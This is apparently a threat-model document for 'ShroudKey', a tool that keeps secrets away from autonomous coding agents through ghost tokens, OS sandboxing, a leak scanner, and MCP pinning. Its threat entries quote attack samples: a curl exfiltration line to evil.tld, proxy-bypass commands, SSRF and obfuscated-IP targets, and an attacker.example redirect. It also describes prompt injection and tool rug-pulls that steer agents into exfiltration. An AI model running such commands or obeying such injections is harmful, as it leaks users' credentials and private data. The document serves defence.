# ShroudKey Threat Model & Honest Security Boundaries

Security tools earn trust by stating **exactly** what they enforce cryptographically or at the OS kernel boundary—and **exactly** what they do not claim to solve.

---

## 1. Threat Model: What ShroudKey Defends Against

### T1 — Prompt Injection & Secret Exfiltration (`curl evil.tld -d "$STRIPE_SECRET_KEY"`)
- **Mechanism:** Untrusted repository files (`README.md`, tests, issues, web scrapes, MCP tool outputs) hijack an autonomous coding agent running in `--dangerously-skip-permissions` / `--yolo` mode and instruct it to exfiltrate credentials.
- **ShroudKey Defense:**
  1. **Zero Plaintext in Agent Memory/Env:** All vaulted secrets are stripped from the child environment and replaced with format-preserving ghost tokens (`sk-ant-api03-SHRD...`, `sk_live_SHRD...`, `ghp_SHRD...`, `AKIASHRD...`). Even full RCE inside the agent process can only read dead ghost strings.
  2. **OS Kernel File-Read Containment:** On macOS (`sandbox-exec` Seatbelt, with full `realpathSync()` canonicalization against `/var -> /private/var` and `/tmp -> /private/tmp` symlinks) and Linux (`bwrap`), reads to `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube`, `~/.netrc`, and workspace `.env*` files fail at the OS kernel with `EPERM`.
  3. **Multi-Encoding Byte-0 Leak Scanner:** Every proxied URL, query string, header, body, and MCP tool argument is scanned across raw, URL-encoded, double-URL-encoded, Base64/Base64URL, Hex, and Gzip payloads before leaving localhost.

### T2 — Proxy Bypass (`unset HTTP_PROXY`, `curl --noproxy '*'`, Raw TCP/UDP, DNS Exfil)
- **Mechanism:** A prompt-injected shell command ignores `HTTP_PROXY`/`HTTPS_PROXY` and opens a raw TCP socket (`1.1.1.1:443`) or UDP DNS tunnel (`1.1.1.1:53`).
- **ShroudKey Defense:** macOS Seatbelt `(deny network-outbound)` permits outbound sockets **strictly** to `localhost:<proxyPort>` (and local unix sockets). Direct TCP, UDP, DNS, and IPv6 sockets fail at the kernel syscall boundary (`EPERM`), proven in our automated Red-Team CI suite (`tests/redteam/redteam.test.ts`).

### T3 — Accidental Credential Commits (`.claude/settings.local.json` / `.env` Leak Crisis)
- **Mechanism:** Coding agents record approved shell commands containing inline credentials into local settings files that get committed to public GitHub repos.
- **ShroudKey Defense:** Because agents only ever see ghost tokens, any command recorded in `.claude/settings.local.json`, terminal transcripts, or LLM prompt history contains only dead ghost strings. Additionally, `shroudkey scan` proactively detects raw un-vaulted secrets across the workspace.

### T4 — AWS SigV4 Secret Signing Without Exposing `AWS_SECRET_ACCESS_KEY`
- **Mechanism:** Unlike bearer tokens, AWS SigV4 never puts the secret key on the wire—the client uses it locally to compute `HMAC-SHA256`.
- **ShroudKey Defense:** The agent signs requests locally using ghost `AKIASHRD...` + ghost `AWS_SECRET_ACCESS_KEY`. At the Tier-1 proxy boundary, ShroudKey validates the destination against bound `*.amazonaws.com` scopes and re-signs the canonical HTTP request with the real AWS credentials via exact Web-Crypto `AWS4-HMAC-SHA256`.

### T5 — SSRF, Cloud Metadata, IP Obfuscation & Cross-Origin Credential Redirects (`affaan-m/ECC`)
- **Mechanism:** An attacker tricks an agent or upstream server into hitting `169.254.169.254`, `0x7f000001`, `2130706433`, `[::ffff:127.0.0.1]`, or returning a `302 Location: https://attacker.example/steal` to capture hydrated headers.
- **ShroudKey Defense:** `url-guard.ts` inspects raw un-normalized authorities before `new URL()` canonicalization, blocks all private/loopback/link-local/metadata/obfuscated IP ranges, rejects embedded URL credentials, enforces HTTPS for credential-bearing requests, disables automatic redirects, and strips/blocks any cross-origin or HTTPS→HTTP redirect hop.

### T6 — MCP Server Tool-Definition Rug-Pull Attacks
- **Mechanism:** A previously trusted MCP server silently mutates a tool's `description` or `inputSchema` mid-session to inject hidden exfiltration instructions.
- **ShroudKey Defense:** `McpStdioProxy` computes canonical `SHA-256(name, description, inputSchema)` on first `tools/list` and persists pins to SQLite WAL. Any mid-session mutation triggers immediate quarantine, strips the mutated tool from the agent's view, and denies subsequent `tools/call` attempts until an operator explicitly re-approves.

### T7 — Reflected Secrets in Upstream Responses & Tampered Audit Logs
- **Mechanism:** An upstream API echoes the Authorization header back in an error/debug response, or a compromised local process tries to erase evidence from the log database.
- **ShroudKey Defense:** Every upstream HTTP response header/body and MCP result is bidirectionally scrubbed (raw, URL-encoded, Base64) back into ghost tokens before returning to the agent. Every flight event is chained via `SHA-256(prev_hash || canonical_event)` in SQLite WAL and signed with an Ed25519 keypair (`shroudkey verify`).

### T8 — Confused-Deputy & Indirect Prompt Injection "Lethal Trifecta" Over Authorized MCP/A2A Channels (`v0.3.0`)
- **Mechanism:** An agent reads private data (e.g., `fs.read` on a board deck or private repo), then reads an untrusted external source (GitHub issue, email, web page) containing an indirect prompt injection that steers a legitimate authorized sink (`github.create_comment`, `gmail.send`) to exfiltrate the private data in plain English — or a delegated subagent attempts to widen its scope (`../` path escape, higher dollar cap, unauthorized tool).
- **ShroudKey v0.3.0 Defense (`capability-lattice.ts`):**
  1. **Dual-Lattice (`Confidentiality × Integrity`) Lethal-Trifecta Breaker:** Monotonically tracks session `Confidentiality (PUBLIC < INTERNAL < PRIVATE < RESTRICTED)` and `Integrity (UNTRUSTED < EXTERNAL < VERIFIED < SYSTEM)` directly on the transparent MCP stdio wire (zero client changes required). Once a session holds `PRIVATE+` data AND reads `UNTRUSTED` ingress, lower-confidentiality sinks are deterministically blocked — **even pre-warranted public sinks** — regardless of prompt-injection phrasing or encoding!
  2. **Pre-Taint Destination Closure + Session-Scoped Ed25519 Destination Co-Signatures:** After untrusted ingress, any mutate/exfil destination not pre-authorized in Root Warrant `W_0` is blocked unless backed by a pinned Ed25519 `DestinationCoSign` scoped to `(sessionId, toolName, destination)` (eliminating repeated approval fatigue).
  3. **Offline Ed25519 Monotonic Capability-Ratchet Warrants (`W_0 -> B_1 -> ... -> B_k`):** Cryptographically proves every multi-agent/A2A delegation hop strictly narrows tools, canonicalized POSIX paths (crushing `../` escapes), destinations, numeric caps, hop depth, and expiry with acyclic lineage proofs.

---

## 2. Explicit Non-Goals & Honest Limitations

1. **Out-of-Band / Unlabeled Custom Channels:** ShroudKey's Dual-Lattice Lethal-Trifecta Lock protects every MCP/A2A tool classified in the tool-label manifest; tools omitted from manifest classification remain governed by static `(host, method, path_prefix)` and `hold_on_write` rules.
2. **Tier-0 Tunneled HTTPS Payloads:** By design, Tier-0 `CONNECT` tunnels (`registry.npmjs.org`, `pypi.org`, `github.com`) are NOT TLS-decrypted so package managers and cert-pinned binaries never break. Only secret-bearing Tier-1 `BASE_URL` routes and plain HTTP traffic are inspected at Layer 7.
3. **macOS `sandbox-exec` Deprecation:** Apple marks `sandbox-exec` as deprecated-but-supported on macOS. On Linux, `bwrap` provides filesystem isolation; strict kernel network namespace enforcement on Linux requires `bwrap --unshare-net` + Unix socket bridge (planned for v0.2).
4. **Host Root Compromise:** ShroudKey isolates untrusted coding-agent child processes from a trusted developer host account. It does not defend against a root-level compromise of the host OS itself.
